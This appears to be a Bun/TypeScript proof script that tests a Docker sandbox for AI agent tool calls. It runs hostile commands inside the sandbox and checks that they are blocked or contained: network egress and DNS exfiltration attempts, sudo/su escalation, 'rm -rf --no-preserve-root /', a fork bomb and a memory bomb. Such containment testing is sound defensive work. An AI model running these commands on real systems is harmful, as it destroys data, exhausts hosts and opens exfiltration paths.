// Proof 2: hostile commands run through the real sandbox and tool path, with positive controls. Exits non-zero on any breach.
import { mkdtempSync, existsSync, readFileSync, writeFileSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
process.env.UAO_INSTANCE = 'proof'; process.env.UAO_HOME ??= mkdtempSync(join(tmpdir(), 'uao-p-'));
const { merge } = await import('../src/config.ts');
const { Sandbox, inventory, stopGateway } = await import('../src/sandbox.ts');
const { exec } = await import('../src/proc.ts');

let bad = 0; const check = (name: string, ok: boolean, note = '') => { if (!ok) bad++; console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${note ? `  (${note})` : ''}`); };
const canary = join(homedir(), `uao-canary-${Date.now()}.txt`); writeFileSync(canary, 'host file');
let hits = 0; const host = Bun.serve({ hostname: '0.0.0.0', port: 0, fetch: () => { hits++; return new Response('host'); } });
const cfg = merge({ memoryMb: 400 }), seen: any[] = [];
const [evil, sibling] = await Promise.all([Sandbox.create('uao-proof-evil', cfg, e => seen.push(e)), Sandbox.create('uao-proof-sibling', cfg, () => {})]);
try {
  await sibling.call('write_file', { path: 'keep.txt', content: 'sibling data' });
  await sibling.call('bash', { command: 'nohup python3 -m http.server 8000 >/dev/null 2>&1 & sleep 1' });
  const sibIp = (await sibling.call('bash', { command: 'hostname -i' })).out.trim();
  check('control: sibling serves on its own address', (await sibling.call('bash', { command: `curl -s -o /dev/null -w %{http_code} --noproxy '*' http://${sibIp}:8000/` })).out.includes('200'), sibIp);
  check('control: host listener answers the host', (await (await fetch(`http://127.0.0.1:${host.port}`)).text()) === 'host'); hits = 0;

  const sh = async (c: string) => (await evil.call('bash', { command: c, timeout_s: 60 }));
  const net = async (name: string, c: string) => { const r = await sh(c); check(`blocked: ${name}`, r.code !== 0, r.out.trim().split('\n').pop()!.slice(0, 90)); };
  const env = (await sh('env')).out;
  check('no credential in the environment', !/(token|secret|api_?key|password|anthropic|gemini|opencode)/i.test(env));
  check('no host mounts', !/ \/(mnt|host|run\/desktop)|9p|drvfs|docker\.sock/.test((await sh('cat /proc/mounts; ls /var/run')).out));
  check('no capabilities', /CapEff:\s*0+\n/.test((await sh('cat /proc/self/status')).out), 'CapEff 0, uid ' + (await sh('id -u')).out.trim());
  await Promise.all([
    net('HTTPS to the internet through the proxy', 'curl -sS -m5 https://example.com'),
    net('direct IP, proxy bypassed', "curl -sS -m5 --noproxy '*' https://1.1.1.1"),
    net('external DNS (exfiltration channel)', 'timeout 5 getent hosts secret.example.com'),
    net('host through host.docker.internal', `curl -sS -m5 --noproxy '*' http://host.docker.internal:${host.port}`),
    net('host through the Docker VM gateway', `curl -sS -m5 --noproxy '*' http://192.168.65.254:${host.port}`),
    net('sibling sandbox', `curl -sS -m5 --noproxy '*' http://${sibIp}:8000/`),
    net('publishing to the registry mirror', 'curl -sSf -m5 -X PUT -d x http://gateway:4873/evil'),
    net('becoming root', 'sudo -n id || su -c id </dev/null'),
  ]);
  check('control: package install works', (await sh('mkdir -p /tmp/k && cd /tmp/k && npm init -y >/dev/null && npm i is-odd')).code === 0);
  check('host listener saw no traffic', hits === 0, `${hits} requests`);
  await Bun.sleep(500); check('gateway logged the blocked request', seen.some(e => !e.ok && /example\.com/.test(e.target)), `${seen.filter(e => !e.ok).length} blocked`);

  await evil.call('write_file', { path: 'x.txt', content: 'x' });
  const rm = await sh('rm -rf --no-preserve-root / 2>/dev/null; ls /work | wc -l');
  check('destructive rm -rf / emptied its own workspace', rm.out.trim().endsWith('0'));
  await evil.call('write_file', { path: 'wip.txt', content: 'work in progress' });
  const t0 = Date.now(), bomb = await evil.call('bash', { command: 'python3 -c "import os\nwhile True: os.fork()"', timeout_s: 5 });
  check('fork bomb ended without help', bomb.code !== 0 && Date.now() - t0 < 60_000, `exit ${bomb.code} after ${Math.round((Date.now() - t0) / 1000)}s`);
  await evil.quiet();
  check('bombed sandbox works again with its files intact', (await evil.call('read_file', { path: 'wip.txt' })).out.includes('work in progress'));
  check('no bomb processes remain', Number((await evil.call('bash', { command: 'ps -e --no-headers | wc -l' })).out.trim()) < 12);
  check('egress policy still applies after recovery', (await evil.call('bash', { command: 'curl -sS -m5 https://example.com' })).code !== 0 && (await evil.call('bash', { command: 'curl -sSf -m8 -o /dev/null http://gateway:4873/is-odd/latest' })).code === 0);
  const oom = await exec(['docker', 'run', '--rm', '--memory', '200m', '--memory-swap', '200m', '--network', 'none', 'uao-worker', 'python3', '-c', 'x=bytearray(900*1024*1024)']);
  check('memory bomb killed by its limit', oom.code !== 0, `exit ${oom.code}`);

  check('host canary intact', existsSync(canary) && readFileSync(canary, 'utf8') === 'host file');
  check('sibling files intact', (await sibling.call('read_file', { path: 'keep.txt' })).out.includes('sibling data'));
  check('sibling still serving', (await sibling.call('bash', { command: `curl -s -o /dev/null -w %{http_code} --noproxy '*' http://${sibIp}:8000/` })).out.includes('200'));
} finally {
  await Promise.all([evil.nuke(), sibling.nuke()]); host.stop(true); (await import('node:fs')).rmSync(canary);
  const left = await inventory(); await stopGateway();
  check('nothing left behind', !left.containers.length && !left.networks.length, JSON.stringify(left));
}
console.log(bad ? `\n${bad} FAILED` : '\nALL PASSED'); process.exit(bad ? 1 : 0);
